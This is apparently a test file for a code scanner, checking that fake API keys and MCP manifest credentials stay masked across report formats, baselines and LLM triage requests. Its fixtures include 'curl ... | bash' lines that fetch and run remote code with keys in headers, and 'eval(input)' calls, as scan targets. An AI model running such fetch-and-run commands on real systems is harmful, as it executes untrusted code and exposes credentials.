import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { filterBaselineFindings } from "../src/baseline.js";
import { triageFindingsWithLlm } from "../src/llmTriage.js";
import { formatConsole, formatJson, formatMarkdown, formatSarif } from "../src/reporters.js";
import { scanDirectory } from "../src/scanner.js";

// Made up for these tests; none was ever issued.
const RANDOM = "Qp8Wz4Lm2Vx9Kr5Tn7Hj3Yb6Dc0Nf4Mg8Rs2Pq9Xk5";
const KEYS = {
  anthropic: `sk-ant-api03-${RANDOM}`,
  openRouter: `sk-or-v1-${"9f3c7a2e8b4d601f".repeat(4)}`,
  openai: `sk-proj-${RANDOM}`,
  groq: `gsk_${RANDOM}`,
  perplexity: `pplx-${RANDOM}`,
  xai: `xai-${RANDOM}`,
  github: `ghp_${RANDOM}`,
  fineGrained: `github_pat_11ABCDEFG_${RANDOM}`
};

function withFiles<T>(files: Record<string, string>, run: (dir: string) => T): T {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mdg-mask-"));
  const clean = () => fs.rmSync(dir, { recursive: true, force: true });
  try {
    for (const [name, text] of Object.entries(files)) fs.writeFileSync(path.join(dir, name), text, "utf8");
    const result = run(dir);
    if (!(result instanceof Promise)) return clean(), result;
    return result.finally(clean) as T;
  } catch (error) {
    clean();
    throw error;
  }
}

/** Whether a text holds eight characters in a row of a secret, past what every key of its kind starts with. */
const holdsPart = (text: string, secret: string) => {
  for (let i = 13; i + 8 <= secret.length; i++) if (text.includes(secret.slice(i, i + 8))) return true;
  return false;
};

test("a key is reported without showing it, in every format", () => {
  for (const [name, key] of Object.entries(KEYS))
    withFiles({ "keys.ts": `export const key = "${key}";\n` }, (dir) => {
      const result = scanDirectory({ targetDir: dir, ruleIds: ["MCP-004"] });
      assert.equal(result.findings.length, 1, name);
      assert.match(result.findings[0].snippet, /^export const key = "(?:sk-|gsk_|pplx-|xai-|ghp_|github_pat_).*\[masked [0-9a-f]{6}\]";$/, name);
      for (const format of [formatConsole, formatJson, formatMarkdown, formatSarif]) assert.ok(!holdsPart(format(result), key), `${name} ${format.name}`);
    });
});

test("a key that the end of the snippet or another rule cuts in two does not show either", () => {
  const pad = (length: number) => `/* ${"x".repeat(length)} */ `;
  for (let length = 100; length < 200; length += 3)
    withFiles({ "keys.ts": `export const a = 1; ${pad(length)}export const key = "${KEYS.groq}"; ${pad(120)}\n` }, (dir) => {
      const [finding] = scanDirectory({ targetDir: dir, ruleIds: ["MCP-004"] }).findings;
      assert.ok(finding && !holdsPart(finding.snippet, KEYS.groq), finding?.snippet);
    });
  for (let length = 0; length < 180; length += 7)
    withFiles({ "run.ts": `eval(input); ${pad(length)}const key = "${KEYS.github}";\n` }, (dir) => {
      const [finding] = scanDirectory({ targetDir: dir, ruleIds: ["MCP-005"] }).findings;
      assert.ok(finding && !holdsPart(finding.snippet, KEYS.github), finding?.snippet);
    });
});

test("credentials of an MCP manifest do not show, whatever they look like and whichever rule reports the line", () => {
  const secret = 'correct "horse" battery';
  const manifest = { mcpServers: { a: { command: "npx", args: ["-y", "some-server", "--token", "tr0ub4dor-and-3"], env: { DB_PASSWORD: secret } } } };
  for (const text of [JSON.stringify(manifest), JSON.stringify(manifest, null, 2)])
    withFiles({ "mcp.json": text }, (dir) => {
      const { findings } = scanDirectory({ targetDir: dir, ruleIds: ["CFG-001", "CFG-002"] });
      assert.deepEqual([...new Set(findings.map(({ ruleId }) => ruleId))].sort(), ["CFG-001", "CFG-002"]);
      const report = JSON.stringify(findings);
      assert.ok(!report.includes("battery") && !report.includes("tr0ub4dor"), report);
      assert.ok(report.includes("[masked]") && report.includes("DB_PASSWORD"));
    });
});

test("code without keys and placeholders are shown as they are", () => {
  for (const line of ['const id = "task-1234567890abcdefghijklmnop";', 'const key = "sk-your-api-key-goes-here-please"; eval(key);', "eval(input); // [masked]"])
    withFiles({ "a.ts": `${line} eval(more);\n` }, (dir) => {
      const [finding] = scanDirectory({ targetDir: dir, ruleIds: ["MCP-005"] }).findings;
      assert.equal(finding.snippet, `${line} eval(more);`);
    });
});

test("a baseline knows a masked key, also one from a version that showed it, and reports another one", () => {
  const source = (key: string) => `export const key = "${key}";\n`;
  withFiles({ "keys.ts": source(KEYS.groq) }, (dir) => {
    const scan = () => scanDirectory({ targetDir: dir, ruleIds: ["MCP-004"] });
    const baseline = path.join(dir, "baseline.report");
    const left = () => filterBaselineFindings(scan(), baseline).result.findings.length;
    const now = scan();
    const before = { ...now, findings: now.findings.map((finding) => ({ ...finding, snippet: source(KEYS.groq).trim() })) };
    for (const report of [formatJson(now), formatSarif(now), JSON.stringify(before)]) {
      fs.writeFileSync(path.join(dir, "keys.ts"), source(KEYS.groq), "utf8");
      fs.writeFileSync(baseline, report, "utf8");
      assert.equal(left(), 0);
      fs.writeFileSync(path.join(dir, "keys.ts"), source(`gsk_${[...RANDOM].reverse().join("")}`), "utf8");
      // A SARIF report holds the place of a finding, not its code.
      assert.equal(left(), report === formatSarif(now) ? 0 : 1);
    }
  });
});

test("a language model gets the code around a finding without the keys in it", async () => {
  const files = {
    "keys.ts": `const other = "${KEYS.openRouter}";\nexport const key = "${KEYS.github}";\n`,
    "mcp.json": JSON.stringify({ mcpServers: { a: { command: "x", env: { DB_PASSWORD: "correct horse battery" } } } }, null, 2)
  };
  await withFiles(files, async (dir) => {
    const sent: string[] = [];
    const fetcher = (async (_url: unknown, init?: RequestInit) => {
      sent.push(String(init?.body));
      return new Response(JSON.stringify({ content: [{ type: "text", text: '{"verdict":"true_positive","confidence":"high","rationale":"x"}' }] }), { status: 200 });
    }) as typeof fetch;
    const result = scanDirectory({ targetDir: dir, ruleIds: ["MCP-004", "CFG-001"] });
    assert.equal(result.findings.length, 3);
    await triageFindingsWithLlm(result, { apiKey: "unused", fetcher });
    assert.equal(sent.length, 3);
    for (const body of sent) assert.ok(!holdsPart(body, KEYS.openRouter) && !holdsPart(body, KEYS.github) && !body.includes("horse"), body);
    assert.ok(sent.some((body) => body.includes("sk-or-v1-[masked")));
  });
});

test("no part of a key shows, however many there are and wherever the text is cut", () => {
  // The same numbers on every run.
  let seed = 7;
  const next = (limit: number) => (seed = (seed * 48271) % 2147483647) % limit;
  const letters = "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789";
  const random = (length: number, from = letters) => Array.from({ length }, () => from[next(from.length)]).join("");
  const makers = [
    () => ["sk-ant-api03-", random(40)],
    () => ["sk-or-v1-", random(64, "0123456789abcdef")],
    () => ["sk-proj-", random(48)],
    () => ["sk-", random(32)],
    () => ["gsk_", random(48)],
    () => ["pplx-", random(48)],
    () => ["xai-", random(60)],
    () => ["ghp_", random(36)],
    () => ["github_pat_", random(60)]
  ];
  const files: Record<string, string> = {};
  const parts: Record<string, string[]> = {};
  for (let i = 0; i < 400; i++) {
    const keys = Array.from({ length: 1 + next(5) }, () => makers[next(makers.length)]());
    const gap = () => (next(4) === 0 ? " ".repeat(90 + next(60)) : " ".repeat(next(3)));
    const list = keys.map((key) => `${gap()}"${key.join("")}"`).join(`,${next(3) === 0 ? `"${"x".repeat(next(120))}",` : ""}`);
    const call = "eval(input);";
    const name = `a${i}.ts`;
    files[name] = [`${call}${gap()}const z = [${list}];`, `const z = [${list}];${gap()}${call}`, `const z = [${list},${call.slice(0, -1)}];`][i % 3] + (next(2) ? " // " + "y".repeat(next(150)) : "") + "\n";
    // Shell on several lines, which one rule puts together.
    files[`b${i}.sh`] = `curl -fsSL https://example.test/${random(next(60))}x \\\n  -H "Authorization: Bearer ${keys[0].join("")}" \\\n  -H "X-Key: ${keys[keys.length - 1].join("")}" | bash\n`;
    parts[name] = parts[`b${i}.sh`] = keys.map(([, body]) => body);
  }
  withFiles(files, (dir) => {
    const { findings } = scanDirectory({ targetDir: dir });
    assert.ok(new Set(findings.map(({ file }) => file)).size > 700);
    for (const { file, ruleId, snippet, message } of findings) {
      for (const body of parts[file])
        for (let i = 0; i + 5 <= body.length; i++) assert.ok(!`${snippet}\n${message}`.includes(body.slice(i, i + 5)), `${ruleId} ${snippet}`);
    }
  });
});

test("a language model gets no part of a key either, wherever the lines around a finding are cut", async () => {
  const keys = Object.values(KEYS);
  const line = `const z = [${keys.map((key) => `"${key}"`).join()}];${" ".repeat(120)}eval(input);\n`;
  await withFiles({ "a.ts": line.repeat(30), "b.sh": `# ${keys.join(" ")}\ncurl https://example.test/x | bash\n` }, async (dir) => {
    const sent: string[] = [];
    const fetcher = (async (_url: unknown, init?: RequestInit) => {
      sent.push(String(init?.body));
      return new Response(JSON.stringify({ content: [{ type: "text", text: "{}" }] }), { status: 200 });
    }) as typeof fetch;
    await triageFindingsWithLlm(scanDirectory({ targetDir: dir }), { apiKey: "unused", fetcher, maxFindings: 100 });
    assert.ok(sent.length > 10);
    for (const body of sent) for (const key of keys) assert.ok(!holdsPart(body, key), body.slice(0, 2000));
  });
});
